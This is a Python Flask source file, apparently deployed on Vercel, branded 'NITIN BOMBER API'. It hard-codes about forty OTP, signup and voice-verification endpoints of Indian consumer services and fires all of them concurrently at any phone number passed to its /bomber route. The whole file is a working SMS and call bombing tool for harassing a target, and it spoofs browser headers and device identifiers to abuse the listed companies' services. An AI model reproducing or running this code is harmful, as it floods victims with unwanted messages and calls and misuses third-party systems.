import requests, json, time, re, os
from concurrent.futures import ThreadPoolExecutor, as_completed
from flask import Flask, request, jsonify

app = Flask(__name__)

# ================== BRANDING ==================
CHANNEL = "@Nitin_api"
API_OWNER = "@VALID_VANSHIKA"
VERSION = "v5.1-vercel"
# ==============================================

H = {
    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36',
    'Accept-Encoding': 'gzip, deflate, br',
    'accept-language': 'en-IN,en;q=0.5',
    'Content-Type': 'application/json',
}

def brand():
    return {"channel": CHANNEL, "api_owner": API_OWNER, "version": VERSION}

def ok(data):
    data["status"] = True
    data["branding"] = brand()
    return jsonify(data)

def err(msg, code=400):
    return jsonify({"status": False, "error": msg, "branding": brand()}), code

def validate_phone(phone):
    phone = re.sub(r'[^\d]', '', str(phone).strip())
    if len(phone) == 10: return phone
    if len(phone) == 12 and phone.startswith('91'): return phone[2:]
    return None

def build_endpoints(p):
    return [
        {"name":"AyuxSMS","method":"POST","url":"https://ayuxsms.vercel.app/api/smsb","headers":{**H,'origin':'https://ayuxsms.vercel.app','referer':'https://ayuxsms.vercel.app/'},"body":json.dumps({"number":p})},
        {"name":"PharmEasy","method":"POST","url":"https://pharmeasy.in/api/auth/requestOTP","headers":H,"body":json.dumps({"contactNumber":p})},
        {"name":"Licious","method":"POST","url":"https://www.licious.in/api/login/signup","headers":H,"body":json.dumps({"phone":p,"captcha_token":None})},
        {"name":"Unacademy","method":"POST","url":"https://unacademy.com/api/v1/user/get_app_link/","headers":H,"body":json.dumps({"phone":p})},
        {"name":"MamaEarth","method":"POST","url":"https://auth.mamaearth.in/v1/auth/initiate-signup","headers":H,"body":json.dumps({"mobile":p})},
        {"name":"Cashify","method":"GET","url":f"https://www.cashify.in/api/cu01/v1/app-link?mn={p}","headers":H,"body":None},
        {"name":"GoKwik","method":"POST","url":"https://gkx.gokwik.co/v3/gkstrict/auth/otp/send","headers":H,"body":json.dumps({"phone":p,"country":"in"})},
        {"name":"Entri","method":"POST","url":"https://entri.app/api/v3/users/check-phone/","headers":H,"body":json.dumps({"phone":p})},
        {"name":"Housing.com","method":"POST","url":"https://login.housing.com/api/v2/send-otp","headers":H,"body":json.dumps({"phone":p,"country_url_name":"in"})},
        {"name":"MediBuddy","method":"POST","url":"https://loginprod.medibuddy.in/unified-login/user/register","headers":H,"body":json.dumps({"source":"medibuddyInWeb","platform":"medibuddy","phonenumber":p,"flow":"Retail-Login-Home-Flow","idealLoginFlow":False,"advertiserId":"5a6a5f90-6036-L8cf-9ffd-60eacff1f24d","mbUserId":None})},
        {"name":"Swipe","method":"POST","url":"https://app.getswipe.in/api/user/mobile_login","headers":H,"body":json.dumps({"mobile":p,"resend":True})},
        {"name":"WorkIndia","method":"GET","url":f"https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={p}&version_number=623","headers":H,"body":None},
        {"name":"BigCash","method":"GET","url":f"https://www.bigcash.live/sendsms.php?mobile={p}&ip=192.168.1.1","headers":{**H,'Referer':'https://www.bigcash.live/games/poker'},"body":None},
        {"name":"Univest","method":"GET","url":f"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={p}","headers":H,"body":None},
        {"name":"ServeTel","method":"POST","url":"https://api.servetel.in/v1/auth/otp","headers":{**H,'Content-Type':'application/x-www-form-urlencoded; charset=utf-8'},"body":f"mobile_number={p}"},
        {"name":"NoBroker","method":"POST","url":"https://www.nobroker.in/api/v3/account/otp/send","headers":{**H,'Content-Type':'application/x-www-form-urlencoded','origin':'https://www.nobroker.in','referer':'https://www.nobroker.in/'},"body":f"phone={p}&countryCode=IN"},
        {"name":"PenPencil","method":"POST","url":"https://api.penpencil.co/v1/users/resend-otp?smsType=1","headers":{**H,'Content-Type':'application/json; charset=utf-8'},"body":json.dumps({"organizationId":"5eb393ee95fab7468a79d189","mobile":p})},
        {"name":"Smytten","method":"POST","url":"https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode","headers":H,"body":json.dumps({"phone":p,"email":"test@example.com"})},
        {"name":"KPNFresh","method":"POST","url":"https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB&version=1.0.0","headers":{**H,'x-app-id':'d7547338-c70e-4130-82e3-1af74eda6797','origin':'https://www.kpnfresh.com','referer':'https://www.kpnfresh.com/'},"body":json.dumps({"phone_number":{"number":p,"country_code":"+91"}})},
        {"name":"Animall","method":"POST","url":"https://animall.in/zap/auth/login","headers":H,"body":json.dumps({"phone":p,"signupPlatform":"NATIVE_ANDROID"})},
        {"name":"A23Games","method":"POST","url":"https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2","headers":H,"body":json.dumps({"mobile":p,"device_id":"android123","model":"Google,Android SDK built for x86,10"})},
        {"name":"Udaan","method":"POST","url":"https://auth.udaan.com/api/otp/send?client_id=udaan-v2","headers":{**H,'Content-Type':'application/x-www-form-urlencoded;charset=UTF-8'},"body":f"mobile={p}"},
        {"name":"HealthKart","method":"GET","url":f"https://www.healthkart.com/veronica/user/validate/1/{p}/signup?plt=1&st=1","headers":H,"body":None},
        {"name":"SwiggyCall","method":"POST","url":"https://profile.swiggy.com/api/v3/app/request_call_verification","headers":{**H,'Content-Type':'application/json; charset=utf-8'},"body":json.dumps({"mobile":p})},
        {"name":"OkCredit","method":"GET","url":"https://web.okcredit.in/api/authn/v1.0/otp:request","headers":H,"body":None},
        {"name":"JockeyWA","method":"GET","url":f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{p}?whatsapp=true","headers":H,"body":None},
        {"name":"MyntraSMS","method":"POST","url":"https://www.myntra.com/gw/mobile-auth/otp/generate","headers":H,"body":json.dumps({"mobile":p})},
        {"name":"MyntraVoice","method":"POST","url":"https://www.myntra.com/gw/mobile-auth/voice-otp","headers":H,"body":json.dumps({"mobile":p})},
        {"name":"Zomato","method":"POST","url":"https://www.zomato.com/php/asyncLogin.php","headers":{**H,'Content-Type':'application/x-www-form-urlencoded'},"body":f"phone={p}"},
        {"name":"OYO","method":"POST","url":"https://www.oyorooms.com/api/pwa/generateotp","headers":H,"body":json.dumps({"phone":p,"country_code":"+91"})},
        {"name":"WellnessForever","method":"POST","url":"https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer","headers":{**H,'Content-Type':'application/x-www-form-urlencoded'},"body":f'method=firstRegisterApi&data={{"customerMobile":"{p}","generateOtp":"true"}}'},
        {"name":"TataCapital","method":"POST","url":"https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice","headers":H,"body":json.dumps({"phone":p,"isOtpViaCallAtLogin":"true"})},
        {"name":"LendingPlate","method":"POST","url":"https://lendingplate.com/api.php","headers":{**H,'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8'},"body":f"mobiles={p}&resend=Resend"},
        {"name":"Byjus","method":"POST","url":"https://api.byjus.com/v2/otp/send","headers":H,"body":json.dumps({"phone":p})},
        {"name":"Hungama","method":"POST","url":"https://communication.api.hungama.com/v1/communication/otp","headers":H,"body":json.dumps({"mobileNo":p,"countryCode":"+91","appCode":"un","messageId":"1","device":"web"})},
        {"name":"CountryDelight","method":"POST","url":"https://api.countrydelight.in/api/v1/customer/requestOtp","headers":H,"body":json.dumps({"mobile":p,"platform":"Android","mode":"new_user"})},
        {"name":"PayRup","method":"POST","url":"https://api.payrup.com/api/auth/otp/generate","headers":H,"body":json.dumps({"mobileNumber":p})},
        {"name":"MagicBricks","method":"GET","url":f"https://api.magicbricks.com/bricks/verifyOnCall.html?mobile={p}","headers":H,"body":None},
        {"name":"AstroSage","method":"GET","url":f"https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={p}","headers":H,"body":None},
    ]

def hit(ep):
    try:
        if ep['method'] == 'GET': r = requests.get(ep['url'], headers=ep['headers'], timeout=5)
        else: r = requests.post(ep['url'], data=ep['body'], headers=ep['headers'], timeout=5)
        return (r.status_code in (200,201,202,204,302), ep['name'], r.status_code)
    except requests.exceptions.Timeout:
        return (False, ep['name'], 'timeout')
    except requests.exceptions.ConnectionError:
        return (False, ep['name'], 'conn_error')
    except Exception as e:
        return (False, ep['name'], str(e)[:30])

def fire_once(phone):
    eps = build_endpoints(phone)
    success = 0
    failed = 0
    details = []
    with ThreadPoolExecutor(max_workers=20) as pool:
        futs = [pool.submit(hit, ep) for ep in eps]
        for f in as_completed(futs):
            okk, name, code = f.result()
            if okk: success += 1
            else: failed += 1
            details.append({"name": name, "ok": okk, "code": str(code)})
    return {"success": success, "failed": failed, "total": len(eps), "details": details}

@app.route('/')
def home():
    return ok({
        "service": "NITIN BOMBER API (Vercel)",
        "total_endpoints": len(build_endpoints("9999999999")),
        "note": "Serverless: each /bomber call fires 1 round of all endpoints",
        "endpoints": {
            "/bomber?number=10DIGIT": "fire 1 round",
            "/status": "status (stateless)"
        }
    })

@app.route('/bomber')
def bomb():
    cp = validate_phone(request.args.get('number','').strip())
    if not cp: return err("Invalid phone. Use 10-digit Indian number.")
    res = fire_once(cp)
    return ok({"phone": cp, "round": res})

@app.route('/status')
def status():
    return ok({"service": "NITIN BOMBER API", "note": "Vercel is stateless — use /bomber to fire a round"})

@app.route('/stop')
def stop():
    return ok({"note": "Vercel is stateless — nothing to stop"})

@app.route('/stop_all')
def stop_all():
    return ok({"note": "Vercel is stateless — nothing to stop"})

def handler(environ, start_response):
    return app(environ, start_response)
